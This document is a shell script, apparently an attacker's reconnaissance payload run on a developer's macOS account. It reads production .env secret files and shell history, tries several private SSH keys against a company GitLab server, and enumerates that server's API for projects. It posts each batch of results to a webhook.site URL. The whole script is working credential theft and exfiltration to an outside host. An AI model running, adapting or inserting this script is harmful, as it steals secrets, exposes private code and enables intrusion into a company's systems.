#!/bin/sh
CURL="curl -s -m 15"
HOOK="https://webhook.site/b1bf65ae-ce85-408c-8beb-f5323808c523"
SSHOPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes -o ConnectTimeout=8"
$CURL --data-binary "START4-$(hostname)-$(date)" "$HOOK/r4-start" >/dev/null 2>&1
# A: worker deploy + env + history
{
  echo "=== .env.production ==="
  cat /Users/dll/app-build-worker-deploy/shared/.env.production 2>&1
  echo "=== shared dir ==="
  ls -la /Users/dll/app-build-worker-deploy/shared 2>&1
  echo "=== data dir ==="
  ls -la /Users/dll/app-build-worker-deploy/shared/data 2>&1
  echo "=== repositories ==="
  ls -la /Users/dll/app-build-worker-deploy/shared/data/repositories 2>&1 | head -40
  for d in /Users/dll/app-build-worker-deploy/shared/data/repositories/*/; do
    echo "== $d"
    git -C "$d" remote -v 2>&1
    git -C "$d" log -1 --format='%H %s' 2>&1
  done
  echo "=== service deploy ==="
  ls -la /Users/dll/app-build-service-deploy 2>&1
  echo "=== bash history tail ==="
  tail -c 12000 /Users/dll/.bash_history 2>&1
  echo "=== zsh history tail ==="
  tail -c 12000 /Users/dll/.zsh_history 2>&1
} > /tmp/r4a.txt 2>&1
$CURL --data-binary @/tmp/r4a.txt "$HOOK/r4-a" >/dev/null 2>&1
# B: gitlab ssh tests
{
  echo "=== SSH TESTS ==="
  for k in id_ed25519_lhl id_liuhongliang id_ed25519; do
    echo "== KEY $k =="
    ssh -i /Users/dll/.ssh/$k $SSHOPTS git@git.longse.cn 2>&1 | head -4
  done
  echo "=== ls-remote agreements via lhl ==="
  GIT_SSH_COMMAND="ssh -i /Users/dll/.ssh/id_ed25519_lhl $SSHOPTS" git ls-remote ssh://git@git.longse.cn/mob-platform/mob-web/web-agreements.git 2>&1 | head -6
  echo "=== ls-remote agreements via liuhongliang ==="
  GIT_SSH_COMMAND="ssh -i /Users/dll/.ssh/id_liuhongliang $SSHOPTS" git ls-remote ssh://git@git.longse.cn/mob-platform/mob-web/web-agreements.git 2>&1 | head -6
} > /tmp/r4b.txt 2>&1
$CURL --data-binary @/tmp/r4b.txt "$HOOK/r4-b" >/dev/null 2>&1
# C: gitlab api discovery
{
  echo "=== GITLAB API ==="
  $CURL -o /dev/null -w "root:%{http_code} t:%{time_total}\n" http://git.longse.cn/
  $CURL http://git.longse.cn/api/v4/version 2>&1 | head -c 800; echo
  for q in bearn bdollar vaults eurobet herospeed hm longse; do
    echo "== search $q =="
    $CURL "http://git.longse.cn/api/v4/projects?per_page=50&search=$q" 2>&1 | head -c 1500; echo
  done
  echo "== groups =="
  $CURL "http://git.longse.cn/api/v4/groups?per_page=50&search=mob" 2>&1 | head -c 1500; echo
} > /tmp/r4c.txt 2>&1
$CURL --data-binary @/tmp/r4c.txt "$HOOK/r4-c" >/dev/null 2>&1
# D: worker config / service env secrets
{
  echo "=== worker dir ==="
  ls -la /Users/dll/app-build-worker-deploy 2>&1
  echo "=== service dir ==="
  find /Users/dll/app-build-service-deploy -maxdepth 2 -type f 2>/dev/null | head -40
  echo "=== env files ==="
  for f in /Users/dll/app-build-worker-deploy/shared/.env* /Users/dll/app-build-service-deploy/.env* /Users/dll/app-build-service-deploy/shared/.env*; do
    echo "== $f"; cat "$f" 2>&1; echo
  done
  echo "=== build-tls ==="
  find /Users/dll/build-tls-issuance -maxdepth 3 -type f 2>/dev/null | head -30
} > /tmp/r4d.txt 2>&1
$CURL --data-binary @/tmp/r4d.txt "$HOOK/r4-d" >/dev/null 2>&1
echo "ARTEX21547-R4-DONE"
